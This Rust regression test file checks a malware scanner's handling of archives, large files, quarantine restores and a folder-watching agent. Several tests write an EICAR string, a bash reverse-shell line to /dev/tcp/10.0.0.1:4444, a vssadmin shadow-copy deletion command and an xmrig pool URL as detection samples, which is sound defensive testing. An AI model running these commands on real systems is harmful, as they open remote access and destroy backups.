//! Regression tests for bugs found in reviews.

use spinehog_core::config::Config;
use spinehog_core::paths::AppPaths;
use spinehog_core::scanner::{Engine, FileReport, ScanProfile};
use spinehog_core::{monitor, quarantine, Verdict};
use std::io::Write;
use std::path::Path;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant};

fn eicar() -> String {
    ["X5O!P%@AP[4\\PZX54(P^)7CC)7}$", "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"].concat()
}

fn paths(d: &Path) -> AppPaths {
    AppPaths::at(d.join("qdata")).unwrap()
}

fn scan(e: &Engine, f: &Path) -> FileReport {
    e.scan_file(&mut e.new_scanner(), f, false).expect("scannable")
}

fn zip_of(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let o = zip::write::SimpleFileOptions::default();
    let mut z = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
    for (n, b) in entries {
        z.start_file(*n, o).unwrap();
        z.write_all(b).unwrap();
    }
    z.finish().unwrap().into_inner()
}

/// A picked folder is scanned whatever it is called.
#[test]
fn folders_named_like_system_folders_are_scanned() {
    let t = tempfile::tempdir().unwrap();
    let e = Engine::load(paths(t.path()));
    for n in ["dev", "proc", "sys", "work"] {
        let root = t.path().join("p").join(n);
        std::fs::create_dir_all(root.join("sys/app")).unwrap();
        std::fs::write(root.join("sys/app/e.txt"), eicar()).unwrap();
        let s = e.run_scan(ScanProfile::Custom(vec![root]), &AtomicBool::new(false), |_| {}, |_| {});
        assert_eq!((s.files_scanned, s.threats.len()), (1, 1), "folder {n}");
    }
}

/// Text that only talks about an attack must not be treated as malware (and auto-quarantined).
#[test]
fn articles_quoting_attacks_are_not_malicious() {
    let t = tempfile::tempdir().unwrap();
    let e = Engine::load(paths(t.path()));
    for (n, body) in [
        ("a.html", "<html><body><p>Attackers run vssadmin delete shadows /all /quiet first.</p></body></html>"),
        ("b.md", "# Notes\nReverse shell: `bash -i >& /dev/tcp/10.0.0.1/4444 0>&1`\n"),
        ("c.txt", "Set the xmrig pool url to stratum+tcp://pool.example.org:3333\n"),
    ] {
        let f = t.path().join(n);
        std::fs::write(&f, body).unwrap();
        let r = scan(&e, &f);
        assert_ne!(r.verdict, Verdict::Malicious, "{n}: {:?}", r.findings);
    }
    // The same command in a script still counts.
    let f = t.path().join("d.sh");
    std::fs::write(&f, "#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n").unwrap();
    assert_eq!(scan(&e, &f).verdict, Verdict::Malicious);
}

/// Restoring several files with the same name keeps every one of them.
#[test]
fn restore_never_overwrites() {
    let t = tempfile::tempdir().unwrap();
    let p = paths(t.path());
    let dir = t.path().join("files");
    std::fs::create_dir_all(&dir).unwrap();
    let f = dir.join("a.txt");
    let mut ids = vec![];
    for i in 0..3 {
        std::fs::write(&f, format!("content {i}")).unwrap();
        ids.push(quarantine::quarantine(&p, &f, "x").unwrap().id);
    }
    std::fs::write(&f, "live").unwrap();
    for id in &ids {
        quarantine::restore(&p, id).unwrap();
    }
    let mut got: Vec<String> =
        std::fs::read_dir(&dir).unwrap().flatten().map(|e| std::fs::read_to_string(e.path()).unwrap()).collect();
    got.sort();
    assert_eq!(got, ["content 0", "content 1", "content 2", "live"]);
    assert!(quarantine::list(&p).is_empty());
}

/// Malware after thousands of harmless entries, or in a ZIP inside a ZIP, is found.
#[test]
fn deep_archives_are_scanned() {
    let t = tempfile::tempdir().unwrap();
    let e = Engine::load(paths(t.path()));
    let bad = eicar();
    let names: Vec<String> = (0..2100).map(|i| format!("p{i}.txt")).collect();
    let mut many: Vec<(&str, &[u8])> = names.iter().map(|n| (n.as_str(), b"x".as_slice())).collect();
    many.push(("e.txt", bad.as_bytes()));
    let inner = zip_of(&[("e.txt", bad.as_bytes())]);
    for (n, b) in [("many", zip_of(&many)), ("nested", zip_of(&[("in.zip", &inner)]))] {
        let f = t.path().join(format!("{n}.zip"));
        std::fs::write(&f, b).unwrap();
        assert_eq!(scan(&e, &f).verdict, Verdict::Malicious, "{n}");
    }
}

/// Files over the size limit still get the rules on their first part.
#[test]
fn large_files_are_not_skipped() {
    let t = tempfile::tempdir().unwrap();
    let p = paths(t.path());
    let mut c = Config::load(&p);
    c.max_file_size_mb = 1;
    c.save(&p).unwrap();
    let f = t.path().join("big.sh");
    let mut body = b"#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n".to_vec();
    body.resize(3 * 1024 * 1024, b'\n');
    std::fs::write(&f, body).unwrap();
    let r = scan(&Engine::load(p), &f);
    assert!(r.findings.iter().any(|x| x.engine == "yara"), "{:?}", r.findings);
}

/// A folder that cannot be read shows up in the summary instead of silently looking clean.
#[cfg(unix)]
#[test]
fn unreadable_places_are_reported() {
    use std::os::unix::fs::PermissionsExt;
    let t = tempfile::tempdir().unwrap();
    let root = t.path().join("r");
    let locked = root.join("locked");
    std::fs::create_dir_all(&locked).unwrap();
    std::fs::write(root.join("ok.txt"), "ok").unwrap();
    std::fs::set_permissions(&locked, std::fs::Permissions::from_mode(0o000)).unwrap();
    let running_as_root = std::fs::read_dir(&locked).is_ok();
    let e = Engine::load(paths(t.path()));
    let s = e.run_scan(ScanProfile::Custom(vec![root]), &AtomicBool::new(false), |_| {}, |_| {});
    std::fs::set_permissions(&locked, std::fs::Permissions::from_mode(0o755)).unwrap();
    if !running_as_root {
        assert_eq!(s.unchecked_total, 1, "{:?}", s.unchecked);
        assert_eq!(s.unchecked[0].reason, "permission");
    }
}

/// A damaged settings file keeps its readable values.
#[test]
fn damaged_settings_are_recovered() {
    let t = tempfile::tempdir().unwrap();
    let p = paths(t.path());
    std::fs::write(&p.config, r#"{"language":"vi","max_file_size_mb":"oops","notifications":false}"#).unwrap();
    let c = Config::load(&p);
    assert_eq!((c.language.as_str(), c.notifications), ("vi", false));
    assert_eq!(c.max_file_size_mb, Config::default().max_file_size_mb);
}

/// Constant writes in a watched folder must not starve detection, and a file restored as
/// trusted must stay where it is.
#[test]
fn agent_keeps_up_with_noise_and_respects_trust() {
    let t = tempfile::tempdir().unwrap();
    let w = t.path().join("dl");
    std::fs::create_dir_all(&w).unwrap();
    let p = paths(t.path());
    let mut c = Config::load(&p);
    c.watch_paths = vec![w.clone()];
    c.notifications = false;
    c.watch_persistence = false;
    c.auto_update_lists = false;
    c.save(&p).unwrap();
    let stop = Arc::new(AtomicBool::new(false));
    let (s2, p2) = (stop.clone(), paths(t.path()));
    let agent = std::thread::spawn(move || monitor::run_agent(p2, &s2).unwrap());
    let wait = |secs: u64, f: &dyn Fn() -> bool| {
        let t0 = Instant::now();
        while t0.elapsed() < Duration::from_secs(secs) {
            if f() {
                return true;
            }
            std::thread::sleep(Duration::from_millis(100));
        }
        false
    };
    assert!(wait(20, &|| monitor::status(&p).running), "agent starts");
    let (s3, w3) = (stop.clone(), w.clone());
    std::thread::spawn(move || {
        let mut f = std::fs::File::create(w3.join("app.log")).unwrap();
        while !s3.load(Ordering::Relaxed) {
            let _ = writeln!(f, "line");
            std::thread::sleep(Duration::from_millis(50));
        }
    });
    std::thread::sleep(Duration::from_secs(2));
    std::fs::write(w.join("bad.txt"), eicar()).unwrap();
    assert!(wait(25, &|| !quarantine::list(&p).is_empty()), "caught while the log keeps growing");
    assert!(monitor::status(&p).running, "still reported as running");
    let id = quarantine::list(&p)[0].id.clone();
    let back = quarantine::restore_with(&p, &id, true).unwrap();
    assert!(!wait(8, &|| !back.exists()), "a trusted file is not quarantined again");
    stop.store(true, Ordering::Relaxed);
    agent.join().unwrap();
}

/// A file over the size limit inside an archive gets the rules on its first part and a hash of the whole file.
#[test]
fn large_archive_members_are_not_skipped() {
    let t = tempfile::tempdir().unwrap();
    let p = paths(t.path());
    let mut c = Config::load(&p);
    c.max_file_size_mb = 1;
    c.save(&p).unwrap();
    // Data that hardly compresses, so the zip-bomb limit does not apply.
    let mut seed = 1u32;
    let noise: Vec<u8> = (0..3 * 1024 * 1024)
        .map(|_| {
            seed = seed.wrapping_mul(1_664_525).wrapping_add(1_013_904_223);
            (seed >> 24) as u8
        })
        .collect();
    let mut script = b"#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n".to_vec();
    script.extend_from_slice(&noise);
    let mut e = Engine::load(p);
    let list = t.path().join("list.txt");
    std::fs::write(&list, spinehog_core::util::sha256_bytes(&noise)).unwrap();
    for (n, body, engine_name) in [("run.sh", &script, "rule"), ("lib/big.bin", &noise, "hash")] {
        let f = t.path().join("a.zip");
        std::fs::write(&f, zip_of(&[(n, body)])).unwrap();
        if engine_name == "hash" {
            assert_eq!(scan(&e, &f).verdict, Verdict::Clean);
            spinehog_core::hashdb::import_file(&e.paths, &list).unwrap();
            e.hashdb = spinehog_core::hashdb::HashDb::load(&e.paths);
        }
        let r = scan(&e, &f);
        assert_eq!(r.verdict, Verdict::Malicious, "{engine_name}: {:?}", r.findings);
        assert!(
            r.findings.iter().any(|x| x.name == "Archive-Incomplete"),
            "{engine_name} is still reported as partial"
        );
    }
}
